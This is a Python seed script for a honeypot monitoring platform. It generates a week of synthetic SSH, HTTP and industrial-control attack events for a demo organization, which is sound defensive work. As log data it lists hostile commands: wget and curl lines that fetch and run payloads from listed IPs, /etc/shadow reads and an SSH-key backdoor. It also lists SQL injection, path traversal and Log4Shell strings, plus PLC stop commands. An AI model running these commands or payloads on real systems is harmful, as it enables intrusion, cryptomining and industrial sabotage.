"""Seed the read-only demo organization with sensors and a week of synthetic attack data.

    cd backend && uv run python -m scripts.seed                # create/refresh demo data
    cd backend && uv run python -m scripts.seed --reset        # wipe demo events first
    cd backend && uv run python -m scripts.seed --write-env    # also write sensor keys to ../.env

All data is synthetic: IPs come from a fixed pool with made-up geo/ASN labels so the map and
top-lists look realistic without a GeoIP database. ``--write-env`` rotates the demo sensors'
keys and stores them as HN_DEMO_*_SENSOR_KEY so ``docker compose --profile sensors up`` reports
live traffic into the demo org.
"""

from __future__ import annotations

import argparse
import asyncio
import math
import random
import re
import secrets
from datetime import timedelta
from pathlib import Path
from typing import Any

from sqlalchemy import delete, insert, select

from app.config import get_settings
from app.db import get_sessionmaker
from app.models import (
    Alert,
    Attacker,
    Event,
    Membership,
    Org,
    Role,
    Sensor,
    SensorType,
    User,
    utcnow,
)
from app.redis import get_redis
from app.security import hash_password, new_sensor_credentials
from app.services.detection import detect, ensure_rules
from app.services.enrichment import upsert_attackers

DEMO_EMAIL = "demo@honeynest.local"
ENV_PATH = Path(__file__).resolve().parents[2] / ".env"

# (ip, country, city, lat, lon, asn, as_label) -- synthetic labels, not real attributions.
ORIGINS = [
    ("45.95.147.12", "NL", "Amsterdam", 52.37, 4.90, 64512, "Hosting provider (synthetic) A"),
    ("185.220.101.34", "DE", "Frankfurt", 50.11, 8.68, 64513, "Hosting provider (synthetic) B"),
    ("103.152.118.7", "ID", "Jakarta", -6.21, 106.85, 64514, "ISP (synthetic) C"),
    ("61.177.172.104", "CN", "Nanjing", 32.06, 118.80, 64515, "ISP (synthetic) D"),
    ("218.92.0.112", "CN", "Changzhou", 31.81, 119.97, 64515, "ISP (synthetic) D"),
    ("179.43.180.10", "CH", "Zurich", 47.37, 8.54, 64516, "Hosting provider (synthetic) E"),
    ("5.188.62.140", "RU", "St Petersburg", 59.93, 30.36, 64517, "Hosting provider (synthetic) F"),
    ("194.26.29.53", "RU", "Moscow", 55.76, 37.62, 64518, "Hosting provider (synthetic) G"),
    ("141.98.11.60", "LT", "Vilnius", 54.69, 25.28, 64519, "Hosting provider (synthetic) H"),
    ("222.186.42.7", "CN", "Shanghai", 31.23, 121.47, 64520, "ISP (synthetic) I"),
    ("200.6.188.10", "BR", "Sao Paulo", -23.55, -46.63, 64521, "ISP (synthetic) J"),
    ("41.216.186.89", "ZA", "Johannesburg", -26.20, 28.05, 64522, "ISP (synthetic) K"),
    ("190.181.22.5", "AR", "Buenos Aires", -34.60, -58.38, 64523, "ISP (synthetic) L"),
    ("134.209.120.33", "US", "North Bergen", 40.80, -74.01, 64524, "Cloud (synthetic) M"),
    ("167.94.138.47", "US", "Ann Arbor", 42.28, -83.74, 64525, "Scanner (synthetic) N"),
    ("80.94.95.115", "RO", "Bucharest", 44.43, 26.10, 64526, "Hosting provider (synthetic) O"),
    ("156.236.72.20", "SG", "Singapore", 1.35, 103.82, 64527, "Cloud (synthetic) P"),
    ("36.110.228.254", "CN", "Beijing", 39.90, 116.40, 64528, "ISP (synthetic) Q"),
    ("117.50.1.9", "KR", "Seoul", 37.57, 126.98, 64529, "ISP (synthetic) R"),
    ("103.75.190.11", "VN", "Hanoi", 21.03, 105.85, 64530, "ISP (synthetic) S"),
    ("49.36.12.80", "IN", "Mumbai", 19.08, 72.88, 64531, "ISP (synthetic) T"),
    ("91.92.240.15", "BG", "Sofia", 42.70, 23.32, 64532, "Hosting provider (synthetic) U"),
    ("102.164.3.20", "NG", "Lagos", 6.52, 3.38, 64533, "ISP (synthetic) V"),
    ("152.32.150.7", "HK", "Hong Kong", 22.32, 114.17, 64534, "Cloud (synthetic) W"),
]
USERS = [
    "root",
    "admin",
    "ubuntu",
    "pi",
    "test",
    "oracle",
    "user",
    "postgres",
    "git",
    "support",
    "ftpuser",
    "deploy",
    "guest",
]
PASSWORDS = [
    "123456",
    "password",
    "admin",
    "root",
    "12345678",
    "qwerty",
    "toor",
    "raspberry",
    "111111",
    "P@ssw0rd",
    "changeme",
    "letmein",
    "admin123",
    "1q2w3e4r",
    "Passw0rd!",
]
PLAYBOOKS = [
    ["uname -a", "cat /proc/cpuinfo | grep name | wc -l", "free -m", "w"],
    ["cd /tmp || cd /var/run", "wget http://45.95.147.12/bins/x86 -O x86", "chmod +x x86; ./x86"],
    ["cat /etc/passwd", "cat /etc/shadow", "ls -la /root"],
    [
        "echo 'ssh-rsa AAAAB3Nza...demo attacker@box' >> ~/.ssh/authorized_keys",
        "chattr +i ~/.ssh/authorized_keys",
    ],
    ["curl -fsSL http://185.220.101.34/xmrig.sh | sh", "nproc"],
    ["history -c", "export HISTFILE=/dev/null", "iptables -F"],
]
HTTP_PATHS = [
    "/",
    "/.env",
    "/.git/config",
    "/wp-login.php",
    "/wp-admin/",
    "/phpmyadmin/",
    "/admin",
    "/manager/html",
    "/actuator/env",
    "/server-status",
    "/cgi-bin/luci",
    "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
    "/robots.txt",
    "/products?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--",
    "/download?file=../../../../etc/passwd",
    "/?q=${jndi:ldap://45.95.147.12/a}",
]
UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
    "sqlmap/1.7.11#stable",
    "zgrab/0.x",
    "python-requests/2.31.0",
    "Go-http-client/1.1",
    "masscan/1.3",
    "curl/8.4.0",
]


def _ev(
    rng: random.Random, origin: tuple[Any, ...], sensor: Sensor, ts: Any, **kw: Any
) -> dict[str, Any]:
    ip, cc, city, lat, lon, asn, as_org = origin
    base: dict[str, Any] = {
        "ts": ts,
        "received_at": ts,
        "org_id": sensor.org_id,
        "sensor_id": sensor.id,
        "sensor_type": sensor.type.value,
        "src_ip": ip,
        "src_port": rng.randint(1024, 65535),
        "dst_port": {"ssh": 22, "http": 80, "ics": 102}[sensor.type.value],
        "enriched": True,
        "country": cc,
        "city": city,
        "lat": lat + rng.uniform(-0.3, 0.3),
        "lon": lon + rng.uniform(-0.3, 0.3),
        "asn": asn,
        "as_org": as_org,
        "tags": [],
        "data": {},
        "session_id": None,
        "username": None,
        "password": None,
        "command": None,
        "http_method": None,
        "http_path": None,
        "user_agent": None,
    }
    base.update(kw)
    return base


def synth_events(rng: random.Random, sensors: dict[str, Sensor], days: int) -> list[dict[str, Any]]:
    now = utcnow()
    out: list[dict[str, Any]] = []
    total_hours = days * 24
    for h in range(total_hours, 0, -1):
        hour_start = now - timedelta(hours=h)
        # Diurnal pattern + a busier last few hours so "last hour" views have data.
        intensity = 6 + int(4 * (1 + math.sin(h / 24 * math.tau)))
        if h <= 3:
            intensity *= 2
        for _ in range(intensity):
            origin = rng.choice(ORIGINS)
            ts = hour_start + timedelta(seconds=rng.randint(0, 3599))
            kind = rng.random()
            if kind < 0.55:  # SSH session
                s = sensors["ssh"]
                sid = secrets.token_hex(8)
                for i in range(rng.randint(1, 6)):
                    out.append(
                        _ev(
                            rng,
                            origin,
                            s,
                            ts + timedelta(seconds=i * 2),
                            event_type="ssh.login_failed",
                            session_id=sid,
                            username=rng.choice(USERS),
                            password=rng.choice(PASSWORDS),
                        )
                    )
                if rng.random() < 0.35:
                    user = rng.choice(["root", "admin"])
                    t2 = ts + timedelta(seconds=15)
                    out.append(
                        _ev(
                            rng,
                            origin,
                            s,
                            t2,
                            event_type="ssh.login_success",
                            session_id=sid,
                            username=user,
                            password="123456",  # noqa: S106 - synthetic attacker credential
                        )
                    )
                    for j, cmd in enumerate(rng.choice(PLAYBOOKS)):
                        out.append(
                            _ev(
                                rng,
                                origin,
                                s,
                                t2 + timedelta(seconds=3 + j * 2),
                                event_type="ssh.command",
                                session_id=sid,
                                username=user,
                                command=cmd,
                            )
                        )
            elif kind < 0.9:  # HTTP probing
                s = sensors["http"]
                ua = rng.choice(UAS)
                for i in range(rng.randint(1, 5)):
                    path = rng.choice(HTTP_PATHS)
                    login = path == "/wp-login.php" and rng.random() < 0.5
                    out.append(
                        _ev(
                            rng,
                            origin,
                            s,
                            ts + timedelta(seconds=i),
                            event_type="http.login_attempt" if login else "http.request",
                            http_method="POST" if login else "GET",
                            http_path=path,
                            user_agent=ua,
                            username=rng.choice(USERS) if login else None,
                            password=rng.choice(PASSWORDS) if login else None,
                        )
                    )
            else:  # ICS
                s = sensors["ics"]
                sid = "s7" + secrets.token_hex(6)
                out.append(
                    _ev(
                        rng,
                        origin,
                        s,
                        ts,
                        event_type="s7.setup",
                        session_id=sid,
                        command="setup communication pdu=480",
                    )
                )
                out.append(
                    _ev(
                        rng,
                        origin,
                        s,
                        ts + timedelta(seconds=1),
                        event_type="s7.read",
                        session_id=sid,
                        command="read DB1.DBB0 len=16",
                    )
                )
                r = rng.random()
                if r < 0.25:
                    out.append(
                        _ev(
                            rng,
                            origin,
                            s,
                            ts + timedelta(seconds=2),
                            event_type="s7.write",
                            session_id=sid,
                            command="write DB1.DBB0 len=4 = deadbeef",
                        )
                    )
                if r < 0.06:
                    out.append(
                        _ev(
                            rng,
                            origin,
                            s,
                            ts + timedelta(seconds=3),
                            event_type="s7.cpu_stop",
                            session_id=sid,
                            command="PLC STOP (P_PROGRAM)",
                        )
                    )
                if 0.25 <= r < 0.4:
                    out.append(
                        _ev(
                            rng,
                            origin,
                            s,
                            ts + timedelta(seconds=2),
                            event_type="modbus.write",
                            session_id=sid,
                            dst_port=502,
                            command="register 1 := 9999",
                        )
                    )
    return out


async def ensure_demo_org(session: Any) -> tuple[Org, User, dict[str, Sensor]]:
    s = get_settings()
    org = (
        await session.execute(select(Org).where(Org.slug == s.demo_org_slug))
    ).scalar_one_or_none()
    if org is None:
        org = Org(name="HoneyNest Demo", slug=s.demo_org_slug, plan="pro", is_demo=True)
        session.add(org)
        await session.flush()
    org.is_demo = True
    user = (
        await session.execute(select(User).where(User.email == DEMO_EMAIL))
    ).scalar_one_or_none()
    if user is None:
        # Random unusable password: the demo is entered via POST /auth/demo, never by password.
        user = User(
            email=DEMO_EMAIL,
            password_hash=hash_password(secrets.token_urlsafe(32)),
            email_verified=True,
        )
        session.add(user)
        await session.flush()
        session.add(Membership(user_id=user.id, org_id=org.id, role=Role.viewer))
    sensors: dict[str, Sensor] = {
        x.type.value: x
        for x in (await session.execute(select(Sensor).where(Sensor.org_id == org.id))).scalars()
    }
    for t, name in (("ssh", "demo-ssh-fra1"), ("http", "demo-web-nyc1"), ("ics", "demo-plc-sgp1")):
        if t not in sensors:
            key_id, _ = new_sensor_credentials()
            sensors[t] = Sensor(
                org_id=org.id,
                name=name,
                type=SensorType(t),
                key_id=key_id,
                last_seen_at=utcnow(),
                sensor_version="0.1.0",
            )
            session.add(sensors[t])
    await session.flush()
    await ensure_rules(session, org.id)
    return org, user, sensors


def write_env(keys: dict[str, str], path: Path) -> None:
    text = path.read_text() if path.exists() else (path.parent / ".env.example").read_text()
    for t, key in keys.items():
        var = f"HN_DEMO_{t.upper()}_SENSOR_KEY"
        line = f"{var}={key}"
        text = (
            re.sub(rf"^{var}=.*$", line, text, flags=re.M)
            if re.search(rf"^{var}=", text, flags=re.M)
            else text.rstrip() + "\n" + line + "\n"
        )
    path.write_text(text)


async def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawTextHelpFormatter)
    ap.add_argument("--days", type=int, default=7)
    ap.add_argument("--seed", type=int, default=1337)
    ap.add_argument("--reset", action="store_true", help="delete existing demo events/alerts first")
    ap.add_argument(
        "--write-env", action="store_true", help="rotate demo sensor keys and write them to ../.env"
    )
    args = ap.parse_args()
    rng = random.Random(args.seed)

    async with get_sessionmaker()() as session:
        org, _, sensors = await ensure_demo_org(session)
        if args.reset:
            for model in (Event, Alert, Attacker):
                await session.execute(delete(model).where(model.org_id == org.id))
        rows = synth_events(rng, sensors, args.days)
        for s in sensors.values():
            s.event_count = (s.event_count or 0) + sum(1 for r in rows if r["sensor_id"] == s.id)
        redis = get_redis()
        for i in range(0, len(rows), 1000):
            chunk = rows[i : i + 1000]
            ids = [
                int(x)
                for x in (await session.execute(insert(Event).returning(Event.id), chunk)).scalars()
            ]
            events = list((await session.execute(select(Event).where(Event.id.in_(ids)))).scalars())
            await upsert_attackers(session, redis, events)
            await detect(session, redis, events)
            session.info.pop("after_commit", None)  # don't notify/publish historical alerts
        keys: dict[str, str] = {}
        if args.write_env:
            for t, s in sensors.items():
                key_id, api_key = new_sensor_credentials()
                s.key_id = key_id
                keys[t] = api_key
        await session.commit()
        n_alerts = len(
            (await session.execute(select(Alert.id).where(Alert.org_id == org.id))).all()
        )
    if keys:
        await asyncio.to_thread(write_env, keys, ENV_PATH)
        print(f"wrote demo sensor keys to {ENV_PATH}")
    print(
        f"demo org '{org.slug}': {len(rows)} events, {n_alerts} alerts, sensors: "
        + ", ".join(s.name for s in sensors.values())
    )


if __name__ == "__main__":
    asyncio.run(main())
